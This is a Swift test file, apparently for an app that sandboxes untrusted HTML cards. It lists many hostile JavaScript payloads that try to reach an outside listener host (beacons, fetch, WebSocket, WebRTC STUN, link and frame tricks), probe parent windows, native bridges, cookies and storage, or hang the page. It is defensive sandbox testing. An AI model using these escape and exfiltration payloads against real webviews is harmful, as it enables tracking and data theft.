import Foundation

/// The attacks: what a hostile card tries. Each asks for a host name of its own, so that what got out names itself.
struct Way {
  enum Out { case web, name, udp } // how a page with no cage is seen to do it
  let name: String
  let html: String
  var out: Out?
  /// How the card may end. A way that breaks the card is as good as one that does nothing.
  var ends: Set<String> = ["live", "broken"]
}

struct Place { // where the listeners are
  let web: UInt16, udp: UInt16, domain: String
  var own: String? // this machine's address in its network, which is not 127.0.0.1
}

func card(_ js: String, _ html: String = "") -> String { "<p>a</p>\(html)<script>\(js)</script>" }
/// Throws when the probe finds something: the app sees the card break.
func reach(_ probe: String) -> String {
  card("{let got;try{got=\(probe)}catch{}if(got)throw Error('reached')}")
}
private func inFrame(_ html: String) -> String {
  let text = String(decoding: try! JSONEncoder().encode(html), as: UTF8.self).replacingOccurrences(of: "<", with: "\\u003c")
  return "{const f=document.createElement('iframe');f.srcdoc=\(text);document.body.append(f)}"
}
/// A frame of the card's own that starts with the only script a frame may start with, and is then given `js` to run.
private func likeOurs(_ js: String) -> String {
  let boot = NomadHubCard.cage.components(separatedBy: "<script>")[1].components(separatedBy: "</script>")[0]
  let text = String(decoding: try! JSONEncoder().encode(js), as: UTF8.self).replacingOccurrences(of: "<", with: "\\u003c")
  return card("addEventListener('message',e=>{if(e.data==='ready')e.source.postMessage(\(text),'*',[new MessageChannel().port1]);"
    + "if(e.data==='reached')throw Error('reached')});\(inFrame("<script>\(boot)</script>"))")
}

/// S-704: every way out known to us.
func waysOut(_ place: Place) -> [Way] {
  func at(_ name: String) -> String { "http://\(name).\(place.domain):\(place.web)/\(name)" }
  func link(_ rel: String, _ href: String) -> String {
    "{const l=document.createElement('link');l.rel='\(rel)';l.href='\(href)';document.head.append(l)}"
  }
  func put(_ html: String) -> String { "document.body.insertAdjacentHTML('beforeend',`\(html)`)" }
  let rtc = "{const p=new RTCPeerConnection({iceServers:[{urls:'stun:stun.\(place.domain):\(place.udp)'},{urls:'stun:127.0.0.1:\(place.udp)'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))}"
  let click = "{const a=document.createElement('a');"
  // The press itself takes the tree out of the page, where the cage does not hear it. Into this window and a new one.
  let gone = [("", ""), ("-blank", "target=_blank")].flatMap { kind, target in [
    Way(name: "label-gone\(kind)", html: card("{\(put("<div id=d><label><a \(target) href='\(at("label-gone\(kind)"))'><input type=checkbox></a></label></div>"));const l=d.firstChild;l.addEventListener('click',()=>d.remove(),{once:true});l.click()}")),
    Way(name: "enter-gone\(kind)", html: card("{\(put("<div id=d><a \(target) href='\(at("enter-gone\(kind)"))'><button id=b>x</button></a></div>"));const k=b,t=d;k.focus();k.addEventListener('keydown',()=>t.remove(),{once:true});for(const e of ['keydown','keypress','keyup'])k.dispatchEvent(new KeyboardEvent(e,{key:'Enter',code:'Enter',keyCode:13,which:13,bubbles:true,cancelable:true}))}")),
    Way(name: "button-moved\(kind)", html: card("{\(put("<p id=d><a \(target) href='\(at("button-moved\(kind)"))'></a></p>"));const a=d.firstChild,b=document.createElement('button');d.remove();document.body.append(b);b.onclick=()=>a.append(b);b.click()}")),
  ] }
  return gone + [
    Way(name: "img", html: card("new Image().src='\(at("img"))'"), out: .web),
    Way(name: "fetch", html: card("fetch('\(at("fetch"))',{mode:'no-cors',keepalive:true}).catch(()=>{})"), out: .web),
    Way(name: "xhr", html: card("{const x=new XMLHttpRequest();x.open('GET','\(at("xhr"))');x.send()}"), out: .web),
    Way(name: "beacon", html: card("navigator.sendBeacon('\(at("beacon"))','a')"), out: .web),
    Way(name: "ws", html: card("new WebSocket('\(at("ws").replacingOccurrences(of: "http", with: "ws"))')"), out: .web),
    Way(name: "sse", html: card("new EventSource('\(at("sse"))')"), out: .web),
    Way(name: "worker", html: card("new Worker(URL.createObjectURL(new Blob([\"importScripts('\(at("worker"))')\"])))"), out: .web),
    Way(name: "module", html: card("import('\(at("module"))').catch(()=>{})"), out: .web),
    Way(name: "script", html: card("{const s=document.createElement('script');s.src='\(at("script"))';document.head.append(s)}"), out: .web),
    Way(name: "nonce", html: card("{const s=document.createElement('script');s.nonce=[...document.querySelectorAll('*')].map(e=>e.nonce).find(Boolean)??'';s.src='\(at("nonce"))';document.head.append(s)}"), out: .web),
    Way(name: "preconnect", html: card(link("preconnect", at("preconnect"))), out: .web),
    Way(name: "bare-address", html: card(link("preconnect", "http://127.0.0.1:\(place.web)")), out: .web),
    Way(name: "dns-prefetch", html: card(link("dns-prefetch", "http://dns-prefetch.\(place.domain)/")), out: .name),
    Way(name: "prefetch", html: card(link("prefetch", at("prefetch")))),
    Way(name: "preload", html: card("{const l=document.createElement('link');l.rel='preload';l.as='image';l.href='\(at("preload"))';document.head.append(l)}"), out: .web),
    Way(name: "modulepreload", html: card(link("modulepreload", at("modulepreload"))), out: .web),
    Way(name: "style", html: card("{const s=document.createElement('style');s.textContent=\"@import url(\(at("import")));@font-face{font-family:x;src:url(\(at("font")))}p{font-family:x;background:url(\(at("style")))}\";document.head.append(s)}"), out: .web),
    Way(name: "video", html: card(put("<video src='\(at("video"))' autoplay muted playsinline></video><audio src='\(at("audio"))'></audio>")), out: .web),
    Way(name: "object", html: card(put("<object data='\(at("object"))'></object><embed src='\(at("embed"))'>")), out: .web),
    Way(name: "svg", html: card(put("<svg><image href='\(at("svg"))' width=9 height=9 /><use href='\(at("use"))#a'/></svg>")), out: .web),
    Way(name: "frame", html: card("{const f=document.createElement('iframe');f.src='\(at("frame"))';document.body.append(f)}"), out: .web),
    Way(name: "rtc", html: card(rtc), out: .udp),
    Way(name: "rtc-srcdoc", html: card(inFrame("<script>\(rtc)</script>")), out: .udp),
    Way(name: "rtc-like-ours", html: likeOurs(rtc)),
    Way(name: "rtc-empty-frame", html: card("{const f=document.createElement('iframe');document.body.append(f);const {RTCPeerConnection}=f.contentWindow;\(rtc)}"), out: .udp),
    Way(name: "inner", html: card(inFrame("<link rel=preconnect href='\(at("inner"))'>")), out: .web),
    Way(name: "location", html: card("location='\(at("location"))'"), out: .web),
    Way(name: "top", html: card("try{top.location='\(at("top"))'}catch{}"), out: .web),
    Way(name: "parent", html: card("try{parent.location.href='\(at("parent"))'}catch{}"), out: .web),
    Way(name: "link", html: card("\(click)a.href='\(at("link"))';a.ping='\(at("ping"))';document.body.append(a);a.click()}"), out: .web),
    Way(name: "detached", html: card("\(click)a.href='\(at("detached"))';a.click()}"), out: .web),
    Way(name: "blank", html: card("\(click)a.target='_blank';a.href='\(at("blank"))';document.body.append(a);a.click()}")),
    Way(name: "download", html: card("\(click)a.download='x';a.href='\(at("download"))';document.body.append(a);a.click()}")),
    Way(name: "blank-as-text", html: card("document.querySelector('a').click()", "<a target=_blank href='\(at("blank-as-text"))'>x</a>")),
    Way(name: "blank-detached", html: card("\(click)a.target='_blank';a.href='\(at("blank-detached"))';a.click()}")),
    Way(name: "open", html: card("try{open('\(at("open"))')}catch{}")),
    Way(name: "form", html: card("{const f=document.createElement('form');f.action='\(at("form"))';document.body.append(f);HTMLFormElement.prototype.submit?f.submit():f.requestSubmit()}"), out: .web),
    Way(name: "refresh", html: card("{const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url=\(at("refresh"))';document.head.append(m)}"), out: .web),
    Way(name: "data-page", html: card("location='data:text/html,<img src=\(at("data-page"))>'")),
    Way(name: "blob-page", html: card("location=URL.createObjectURL(new Blob([\"<img src='\(at("blob-page"))'>\"],{type:'text/html'}))")),
    Way(name: "scheme", html: card("\(click)a.href='tel:000';a.click();a.href='https://\(place.domain)/';a.click()}")),
  ]
}

/// S-703, S-705, S-706, S-708: each breaks the card if it reaches what it looks for.
let reaches: [Way] = [
  ("parent-document", "parent.document"), ("top-location", "top.location.href"), ("frame-element", "window.frameElement"),
  ("handlers", "Object.keys(window.webkit?.messageHandlers??{}).length||window.webkit?.messageHandlers&&'x' in window.webkit.messageHandlers"),
  ("bridges", "window.flutter_inappwebview??window.__TAURI__"),
  ("local-storage", "(localStorage.setItem('a','b'),1)"), ("session-storage", "(sessionStorage.setItem('a','b'),1)"),
  ("cookie", "(document.cookie='a=b',document.cookie)"), ("clipboard", "navigator.clipboard??document.execCommand"),
  ("camera", "navigator.mediaDevices"), ("share", "navigator.share"),
  ("speech", "window.speechSynthesis??window.SpeechSynthesisUtterance"),
  ("sound", "window.AudioContext??window.webkitAudioContext??window.Audio??document.createElement('audio').play??('srcObject' in document.createElement('audio'))"),
  ("full-screen", "document.body.requestFullscreen??document.body.webkitRequestFullscreen"),
  ("video-full-screen", "['webkitEnterFullscreen','webkitEnterFullScreen','webkitSetPresentationMode','requestPictureInPicture','webkitShowPlaybackTargetPicker'].some(n=>n in document.createElement('video'))"),
  ("picker", "document.createElement('input').showPicker??document.createElement('select').showPicker"),
  ("bubbles", "HTMLInputElement.prototype.setCustomValidity??HTMLFormElement.prototype.reportValidity??HTMLElement.prototype.attachInternals"),
  ("history", "history.pushState??history.back"), ("window", "window.open"), ("write", "document.write??document.open"),
  ("empty-frame", "(()=>{const f=document.createElement('iframe');document.body.append(f);return f.contentDocument??f.contentWindow.Element??f.contentWindow.open})()"),
  ("rtc-object", "window.RTCPeerConnection??window.webkitRTCPeerConnection"),
].map { Way(name: $0, html: reach($1), ends: ["live"]) } + [
  Way(name: "later", html: card("for(const p of [()=>new Promise((y,n)=>{const r=indexedDB.open('x');r.onsuccess=y;r.onerror=n}),()=>caches.open('x'),()=>new Promise((y,n)=>navigator.geolocation.getCurrentPosition(y,n))])Promise.resolve().then(p).then(()=>{throw Error('reached')},()=>{})"), ends: ["live"]),
  Way(name: "a-throw-is-seen", html: card("throw Error('reached')"), ends: ["broken"]),
  Way(name: "a-late-throw-is-seen", html: card("setTimeout(()=>{throw Error('x')},900)"), ends: ["broken"]),
]

/// S-703, S-707, S-709 and what an honest card needs: the card stays where it is, and alive.
let stays: [Way] = [
  ("sample", card("""
    const $=(id)=>document.getElementById(id);let ready=0;
    addEventListener('DOMContentLoaded',()=>ready++);window.onload=()=>{
      if(ready!==1)throw Error('events');if(!getComputedStyle(document.documentElement).getPropertyValue('--chart-1').startsWith('#'))throw Error('theme');
      $('b').click();$('r').value=7;$('r').dispatchEvent(new Event('input'));if($('o').textContent!=='17')throw Error('controls')};
    $('b').onclick=()=>$('o').textContent=10;$('r').oninput=(e)=>$('o').textContent=+$('o').textContent+ +e.target.value;
    """, "<title>Sample</title><button id=b>+</button><input id=r type=range max=9><output id=o>0</output>")),
  ("markup-title", "<title></script><script>parent.x=1</script></title><p>a</p>"),
  ("markup-comment", "<p>a <!-- </iframe></script><h1>out</h1></p>"),
  ("markup-script", "<p>a</p><script>const s='<\\/script><!--'</script>"),
  ("markup-separator", "<p>\u{2028}a\u{2029}</p>"),
  ("anchor", card("{const a=document.createElement('a');a.setAttribute('href','#x');document.body.append(a);a.click();location.hash='y'}", "<p id=x>x</p>")),
  ("empty-frame-is-foreign", card("{const f=document.createElement('iframe');document.body.append(f);let said='nothing';try{f.contentWindow.Element}catch(e){said=e.name}if(said!=='SecurityError')throw Error(said)}")),
  ("back", card("try{history.back()}catch{}try{history.go(-1)}catch{}")),
  ("messages", card("for(let i=0;i<1e4;i++)parent.postMessage(i,'*')")),
  ("forged-words", card("const real=MessagePort.prototype.postMessage;MessagePort.prototype.postMessage=function(m){real.call(this,m);for(const x of [null,1,'open',{type:'open',url:'x'},{type:'height',value:-1},{type:'height',value:1e9},{type:'height',value:'900'},{type:'height',value:NaN},{type:'pong',n:-1},{type:'pong',n:1e9},{type:'pong',n:'9'},{type:'pong',n:.5}])real.call(this,x)}")),
].map { Way(name: $0, html: $1, ends: ["live"]) }

/// The bridge's own attacks with links (bridge/test/stubs/links.ts at 096a189, evaluated into links.json): what makes a link
/// act with nobody's hand on it, and what gives an element an address. One that says it got its way loops, so it is seen.
@MainActor func links(_ place: Place, _ table: String) -> [Way] {
  let file = Bundle.main.url(forResource: "links", withExtension: "json")!
  let all = try! JSONDecoder().decode([String: [String: String]].self, from: Data(contentsOf: file))
  return all[table]!.sorted { $0.key < $1.key }.enumerated().map { number, one in
    let host = "\(table)-\(number)"
    return Way(name: one.key, html: card("const U='http://\(host).\(place.domain):\(place.web)/\(host)';let info='';\(one.value);if(info)for(;;);"), out: .web)
  }
}

/// A frame of the card's own has no lock on links, no policy stops a frame made of `srcdoc`, and a press on a link into
/// a new window connects before the rules are asked. As text, and with code of its own that presses.
func nested(_ place: Place) -> [Way] {
  func at(_ name: String) -> String { "http://\(name).\(place.domain):\(place.web)/\(name)" }
  let blank = "{const a=document.createElement('a');a.target='_blank';"
  return [
    Way(name: "nested-text", html: card(inFrame("<link rel=preconnect href='\(at("nested-text-link"))'><img src='\(at("nested-text-img"))'><a target=_blank href='\(at("nested-text-blank"))'>x</a>"))),
    Way(name: "nested-img", html: likeOurs("new Image().src='\(at("nested-img"))'")),
    Way(name: "nested-preconnect", html: likeOurs("{const l=document.createElement('link');l.rel='preconnect';l.href='\(at("nested-preconnect"))';document.head.append(l)}")),
    Way(name: "nested-blank", html: likeOurs("\(blank)a.href='\(at("nested-blank"))';document.body.append(a);a.click()}")),
    Way(name: "nested-blank-detached", html: likeOurs("\(blank)a.href='\(at("nested-blank-detached"))';a.click()}")),
  ]
}

/// An address instead of a name: this machine's own two, that of a neighbour in its network, and one that is kept for
/// documentation, which nobody has. By the first press the link is out of the page, or it would not connect.
func addressed(_ place: Place) -> [Way] {
  guard let own = place.own, let end = own.lastIndex(of: "."), let last = Int(own[own.index(after: end)...]) else { return [] }
  return [("loopback", "127.0.0.1"), ("own", own), ("neighbour", "\(own[...end])\(last ^ 1)"), ("outside", "[2001:db8::1]")].flatMap { name, address in
    let url = "http://\(address):\(place.web)/\(name)"
    return [
      Way(name: "\(name)-preconnect", html: card("{const l=document.createElement('link');l.rel='preconnect';l.href='\(url)';document.head.append(l)}")),
      Way(name: "\(name)-blank", html: card("{const a=document.createElement('a');a.target='_blank';a.href='\(url)';a.click()}")),
    ]
  }
}

/// Functions of another world would go round the cage: a frame the card makes has to be foreign to it.
let foreign: [Way] = [
  ("contentWindow", "document.body.append(f)", "f.contentWindow"),
  ("window[0]", "document.body.insertAdjacentHTML('beforeend','<iframe></iframe>')", "window[0]"),
  ("srcdoc", "f.srcdoc='<p>';document.body.append(f)", "f.contentWindow"),
  ("allow-same-origin", "f.sandbox='allow-same-origin allow-scripts allow-popups';document.body.append(f)", "f.contentWindow"),
  ("frameset", "const s=document.createElement('frameset');s.innerHTML='<frame>';document.documentElement.append(s)", "window[0]"),
].flatMap { name, make, get in [("at once", "ask()"), ("later", "setTimeout(ask,300)")].map { when, ask in
  Way(name: "\(name), \(when)", html: card("const f=document.createElement('iframe');\(make);const ask=()=>{let said='nothing';try{\(get).HTMLElement.prototype.click}catch(e){said=e.name}if(said!=='SecurityError')throw Error(said)};\(ask)"), ends: ["live"])
} }

/// S-711: the card that does not answer.
let hangs: [Way] = [
  Way(name: "loop-at-start", html: card("for(;;);"), ends: ["silent"]),
  Way(name: "loop-later", html: card("setTimeout(()=>{for(;;);},900)"), ends: ["silent"]),
  Way(name: "loop-forged-pong", html: card("const real=MessagePort.prototype.postMessage;MessagePort.prototype.postMessage=function(m){real.call(this,m);for(let n=0;n<200;n++)real.call(this,{type:'pong',n})};setTimeout(()=>{for(;;);},900)"), ends: ["silent"]),
]

/// A frame the card makes runs nothing: the app lets two pages through, and this would be the third. A copy that lets
/// them all through shows that it would run, and what it has got beyond what the cage took from the card.
let innerRuns = Way(name: "inner-runs", html: likeOurs("parent.postMessage('reached','*')"), ends: ["live"])
let innerFrame = Way(name: "inner-frame", html: likeOurs("""
  const has=['speechSynthesis','AudioContext','webkitAudioContext','open'].filter(n=>n in window).concat(['clipboard','mediaDevices','share'].filter(n=>n in navigator),document.execCommand?['execCommand']:[]);
  if(has.length)parent.postMessage('reached','*')
  """), ends: ["live"])
